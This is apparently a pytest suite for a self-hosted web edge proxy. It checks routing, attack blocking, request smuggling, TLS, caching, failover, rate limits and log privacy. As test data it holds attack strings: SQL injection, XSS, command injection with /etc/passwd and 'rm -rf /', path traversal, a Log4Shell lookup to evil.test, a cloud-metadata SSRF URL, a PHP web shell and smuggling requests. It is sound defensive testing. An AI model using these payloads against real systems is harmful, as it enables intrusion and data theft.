"""The real edge of compose.yaml, in front of two made-up copies of the api (edge.yaml). Needs only Docker: python -m pytest tests/hosted/test_edge.py
It attacks nothing but the edge it starts itself."""
import concurrent.futures as cf, http.client, json, re, socket, ssl, subprocess, time
from pathlib import Path
import pytest

HERE = Path(__file__).resolve().parent
PORT = 18443
COOKIE = "__Host-deepcut=Zk3_abc-DEF0123456789abcdefghijklmnopqrstuv"
TLS = ssl.create_default_context()


def compose(*args):
    done = subprocess.run(["docker", "compose", "-f", str(HERE / "edge.yaml"), *args], capture_output=True, text=True)
    assert done.returncode == 0, done.stderr[-2000:]
    return done.stdout

@pytest.fixture(scope="module", autouse=True)
def edge(tmp_path_factory):
    compose("down", "-v")
    compose("up", "-d", "--wait")
    TLS.load_verify_locations(cadata=compose("exec", "-T", "edge", "cat", "/run/deepcut/ca.crt"))
    yield
    compose("down", "-v")

@pytest.fixture
def fresh():
    """An edge that has counted nothing and holds nothing in its cache."""
    compose("restart", "edge")
    for _ in range(50):
        try: return ask("/robots.txt")
        except OSError: time.sleep(.2)

class Answer:
    def __init__(self, r): self.status, self.headers, self.body = r.status, r.headers, r.read()
    json = property(lambda self: json.loads(self.body))

def ask(path, method="GET", body=None, connection=None, **headers):
    c = connection or http.client.HTTPSConnection("localhost", PORT, context=TLS, timeout=20)
    if body is not None and not isinstance(body, (str, bytes)): body = json.dumps(body); headers.setdefault("Content-Type", "application/json")
    c.request(method, path, body, {"User-Agent": "Mozilla/5.0 (Macintosh)", "Accept": "*/*", "Cookie": COOKIE, **({"X-Feed": "1"} if method != "GET" else {}), **{k.replace("_", "-"): v for k, v in headers.items()}})
    try: return Answer(c.getresponse())
    finally: connection or c.close()

def raw(text, wait=5):
    with TLS.wrap_socket(socket.create_connection(("localhost", PORT), wait), server_hostname="localhost") as s:
        s.sendall(text)
        return s.recv(4096).decode("latin1")


# What gets through, and how it looks to the api

def test_a_request_arrives_whole():
    r = ask("/api/rate?a=b", "POST", {"id": "abc", "good": True}, Origin="https://localhost:8443").json
    assert r["path"] == "/api/rate?a=b" and json.loads(r["body"]) == {"id": "abc", "good": True}
    assert r["headers"]["cookie"] == COOKIE and r["headers"]["x-feed"] == "1" and r["headers"]["origin"] == "https://localhost:8443"
    assert ask("/api/topics/custom-x", "DELETE").status == 200 and ask("/api/account", "DELETE", {"email": "o'brien+x@example.com"}).status == 200

def test_nobody_writes_their_own_address():
    h = ask("/api/state", X_Deepcut_Address="9.9.9.9", X_Real_IP="9.9.9.9", X_Forwarded_For="9.9.9.9", Forwarded="for=9.9.9.9", X_Forwarded_Host="evil.test", X_Request_Id="mine-mine-mine").json["headers"]
    assert "9.9.9.9" not in json.dumps(h) and "evil" not in json.dumps(h) and re.fullmatch("[0-9a-f]{32}", h["x-request-id"]) and re.fullmatch(r"[\d.]+", h["x-deepcut-address"])

def test_the_apis_own_errors_stay():
    for path, status in (("/api/no", 401), ("/api/fault", 500), ("/api/busy", 503)):
        r = ask(path)
        assert r.status == status and r.json["copy"]
    assert r.headers["Retry-After"] == "7"

def test_people_may_write_what_they_like():
    """Words that look like an attack, in the places where people write words."""
    for words in ("union select explained", "' OR 1=1 --", "<script>alert(1)</script>", "cat /etc/passwd | grep root; ls -la", "sleep() in mysql", "ann's \"best\" & worst"):
        quoted = "".join(f"%{b:02x}" for b in words.encode())
        assert ask("/api/find?q=" + quoted).status == ask("/api/ask?topics=sql&words=" + quoted).status == 200, words
        assert ask("/api/topics", "POST", {"name": words}).status == 200, words
        assert ask("/api/early", "POST", {"email": "ann@example.com", "find": words}).status in (200, 429), words
        assert ask("/api/tonight", "POST", {"night": "2027-01-02", "picks": [{"id": "abc", "reasons": [words], "catch": words}]}).status == 200, words
        assert ask("/api/path", "POST", {"topic": "sql", "path": {"steps": [{"name": words, "videos": ["abc"] * 20}] * 20, "out": ["abc"] * 500}}).status == 200, words
    assert ask("/api/shown", "POST", {"ids": ["nU2a2lm6vDE"] * 500, "at": 1.5}).status == 200


# What doesn't get through

@pytest.mark.parametrize("path", ["/api/feed?topics=%27%20OR%201%3D1%20--%20", "/api/feed?topics=1%20UNION%20SELECT%20password%20FROM%20people", "/api/path?topic=%3Cscript%3Ealert(1)%3C/script%3E", "/api/tonight?x=%27%20OR%201%3D1%20--%20",
    "/api/feed?topics=;cat%20/etc/passwd", "/api/state?file=../../../../etc/passwd", "/api/state?x=$%7Bjndi:ldap://evil.test/a%7D", "/api/state?u=http://169.254.169.254/latest/meta-data/", "/api/find?q=x&other=%27%20OR%201%3D1%20--%20"])
def test_attacks_in_the_address(path):
    r = ask(path)
    assert r.status == 403 and r.json == {"error": "Deepcut can not accept this request."} and "max-age" in r.headers["Strict-Transport-Security"]

@pytest.mark.parametrize("headers, body", [({}, {"id": "x' OR 1=1 --", "good": True}), ({}, {"id": "<img src=x onerror=alert(1)>"}), ({"User_Agent": "sqlmap/1.8"}, {"id": "a"}), ({"Content_Type": "application/xml"}, "<a/>"),
    ({"Content_Type": "text/plain"}, "{}"), ({"Referer": "${jndi:ldap://evil.test/a}"}, {"id": "a"})])
def test_attacks_in_body_and_headers(headers, body): assert ask("/api/rate", "POST", body, **headers).status == 403

def test_size_and_shape():
    assert ask("/api/rate", "POST", {"id": "a" * 20_000}).status == 413
    assert ask("/api/rate", "POST", "{broken", Content_Type="application/json").status == 400
    assert ask("/api/rate", "POST", "[" * 50 + "]" * 50, Content_Type="application/json").status == 400
    assert ask("/api/state?x=" + "a" * 9000).status == 413
    for method in ("PUT", "PATCH", "OPTIONS", "TRACE"): assert ask("/api/state", method).status in (403, 405), method
    assert ask("/app.js", "POST", {}).status == 403
    for path in ("/../../etc/passwd", "/%2e%2e/%2e%2e/etc/passwd", "/%00"): assert ask(path).status in (400, 403), path

def test_only_known_addresses():
    for path in ("/healthz", "/readyz", "/.git/config", "/.env", "/admin", "/app.js.bak", "/refusal/busy", "/wp-login.php"):
        r = ask(path)
        assert r.status in (403, 404) and r.json["error"], path

def test_two_requests_dressed_as_one():
    """Request smuggling: what disagrees about its length, or spells a header oddly, is refused and not passed on."""
    head = b"POST /api/rate HTTP/1.1\r\nHost: localhost\r\nUser-Agent: x\r\nAccept: */*\r\n"
    for rest in (b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", b"Content-Length: 4\r\nContent-Length: 5\r\n\r\nabcd", b"Transfer-Encoding: xchunked\r\n\r\n0\r\n\r\n"):
        assert re.match(r"HTTP/1.1 (4|501)", raw(head + rest)), rest

def test_a_slow_sender_is_hung_up_on():
    with TLS.wrap_socket(socket.create_connection(("localhost", PORT), 15), server_hostname="localhost") as s:
        s.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n")
        began = time.time()
        try: assert b"200" not in s.recv(100)
        except OSError: pass
        assert 8 < time.time() - began < 13


# TLS

def test_tls():
    def version(**kw):
        c = ssl.create_default_context(cadata=ca)
        for k, v in kw.items(): setattr(c, k, v)
        with c.wrap_socket(socket.create_connection(("localhost", PORT), 5), server_hostname="localhost") as s: return s.version()
    ca = compose("exec", "-T", "edge", "cat", "/run/deepcut/ca.crt")
    assert version() == "TLSv1.3" and version(maximum_version=ssl.TLSVersion.TLSv1_2) == "TLSv1.2"
    old = ssl.create_default_context(cadata=ca)
    old.minimum_version, old.maximum_version = ssl.TLSVersion.TLSv1, ssl.TLSVersion.TLSv1_1
    old.set_ciphers("ALL:@SECLEVEL=0")
    with pytest.raises(OSError), old.wrap_socket(socket.create_connection(("localhost", PORT), 5), server_hostname="localhost"): pass

def test_http_goes_to_https():
    c = http.client.HTTPConnection("localhost", PORT, timeout=5)
    c.request("GET", "/?x=1")
    r = c.getresponse()
    assert r.status == 301 and r.headers["Location"].startswith("https://localhost")

def test_another_name_finds_nothing():
    with pytest.raises((http.client.RemoteDisconnected, ConnectionError)): ask("/", Host="evil.test")


# Cache, balancing, kept connections

def test_files_come_from_the_cache(fresh):
    with cf.ThreadPoolExecutor(20) as pool: answers = list(pool.map(lambda n: ask(f"/app.js?n={n}").json, range(40)))
    assert len({(a["copy"], a["times"]) for a in answers}) == 1                          # one request to one copy, for all of them
    assert "cookie" not in answers[0]["headers"] and answers[0]["path"] == "/app.js" and answers[0]["headers"]["host"] == "localhost"
    assert ask("/app.js", Accept_Encoding="gzip").headers["Content-Encoding"] == "gzip"
    seen = [(a["copy"], a["times"]) for a in (ask("/new.js").json for _ in range(4))]
    assert len(set(seen)) == 4                                                           # what says no-store isn't kept

def test_connections_are_kept_and_work_is_shared(fresh):
    c = http.client.HTTPSConnection("localhost", PORT, context=TLS)
    with cf.ThreadPoolExecutor(8) as pool: answers = list(pool.map(lambda _: ask("/api/state").json, range(80)))
    assert len({a["copy"] for a in answers}) == 2
    assert len({(a["copy"], a["port"]) for a in answers}) < 50                           # without keeping them it would be 80
    assert all(a["headers"].get("connection") is None for a in answers)
    assert ask("/api/state", connection=c).status == ask("/api/state", connection=c).status == 200

def test_a_change_is_never_sent_twice(fresh):
    before = sum(times("/api/die"))
    assert ask("/api/die", "POST", {}).status == 503
    assert sum(times("/api/die")) == before + 1

def times(path):
    """How often each copy was asked for this, from the edge's log."""
    lines = [json.loads(x) for x in compose("logs", "--no-log-prefix", "edge").splitlines() if x.startswith("{")]
    return [len(x["api_status"].split(",")) for x in lines if x["route"] == path]

def test_when_copies_die(fresh):
    ask("/app.css"); ask("/short.js")
    copies = compose("ps", "-q", "api").split()
    try:
        subprocess.run(["docker", "kill", copies[0]], check=True, capture_output=True)
        statuses = [ask("/api/state").status for _ in range(20)]
        assert statuses.count(200) >= 18 and statuses[5:] == [200] * 15                  # at most a moment, which the app bridges by asking again
        subprocess.run(["docker", "kill", copies[1]], check=True, capture_output=True)
        r = ask("/api/state")
        assert r.status == 503 and r.headers["Retry-After"] == "3" and r.json["error"].endswith(".")
        assert ask("/app.css").status == 200 and ask("/short.js").status == 200          # the page still opens, even when its files are old
    finally: compose("up", "-d", "--wait", "api")
    for _ in range(40):                                                                  # the new copies have new addresses, and the edge finds them
        if ask("/api/state").status == 200: break
        time.sleep(.5)
    assert ask("/api/state").status == 200


# Limits for one address

def flood(path, times, **rest):
    with cf.ThreadPoolExecutor(20) as pool: return list(pool.map(lambda _: ask(path, **rest), range(times)))

def test_a_flood_is_slowed(fresh):
    answers = flood("/api/state", 300)
    slow = [a for a in answers if a.status == 429]
    assert len(slow) > 50 and sum(a.status == 200 for a in answers) >= 100 and slow[0].headers["Retry-After"] == "5" and slow[0].json["error"]
    assert ask("/app.js").status == 200                                                  # files have a count of their own
    time.sleep(2)
    assert ask("/api/state").status == 200

def test_guessing_codes_is_slowed(fresh):
    statuses = [a.status for a in flood("/api/account/session", 30, method="POST", body={"email": "ann@example.com", "code": "12345678"})]
    assert 10 <= statuses.count(200) <= 13 and statuses.count(429) >= 17


def test_early_access_has_a_short_address():
    assert ask("/early").json["path"] == "/early.html" and b"Allow: /early\n" in ask("/robots.txt").body

def test_asking_for_early_access_is_slowed(fresh):
    statuses = [a.status for a in flood("/api/early", 30, method="POST", body={"email": "ann@example.com"})]
    assert 10 <= statuses.count(200) <= 13 and statuses.count(429) >= 17


# The log

def test_the_log_holds_nothing_personal(fresh):
    ask("/api/find?q=secretword"); ask("/api/topics/secrettopic", "DELETE"); ask("/api/feed?topics=%27%20OR%201%3D1%20--%20secretattack"); ask("/secretpath/x")
    log = compose("logs", "--no-log-prefix", "edge")
    lines = [json.loads(x) for x in log.splitlines() if x.startswith("{")]
    assert "secret" not in log and "Zk3_abc" not in log
    assert [(x["route"], x["status"]) for x in lines[-4:]] == [("/api/find", 200), ("/api/topics", 200), ("/api/feed", 403), ("-", 404)]
    assert all(re.fullmatch(r"\d+\.\d+\.\d+\.0", x["from"]) and x["id"] for x in lines)


def test_a_batch_of_videos_arrives_whatever_their_titles_say():
    """As server/send.py sends it, with the most values it puts in one. The api checks each of them."""
    odd = ["' OR 1=1 -- SQL injection explained", "<script>alert(1)</script> and other XSS", "cat /etc/passwd; rm -rf / in 100 seconds", "${jndi:ldap://x} Log4Shell", "../../etc/shadow", "<?php system($_GET['c']); ?>"]
    videos = [{"id": f"v{i}", "title": odd[i % len(odd)], "channel": "One", "channel_id": "UC" + "a" * 22, "views": 5, "secs": 900, "published_at": 1, "age_unit": "mo", "snippet": odd[-1 - i % len(odd)]} for i in range(60)]
    r = ask("/api/library", "POST", {"videos": videos}, Authorization="Bearer abc", User_Agent="Deepcut")
    assert r.status == 200 and json.loads(r.json["body"]) == {"videos": videos} and r.json["headers"]["authorization"] == "Bearer abc"
    assert ask("/api/library", "POST", {"searches": [{"topic": "a", "query": "q", "at": 1, "ids": ["x" * 11] * 97}] * 10}).status == 200
    assert ask("/api/library", "POST", b"x" * 20_001, Content_Type="application/json").status == 413
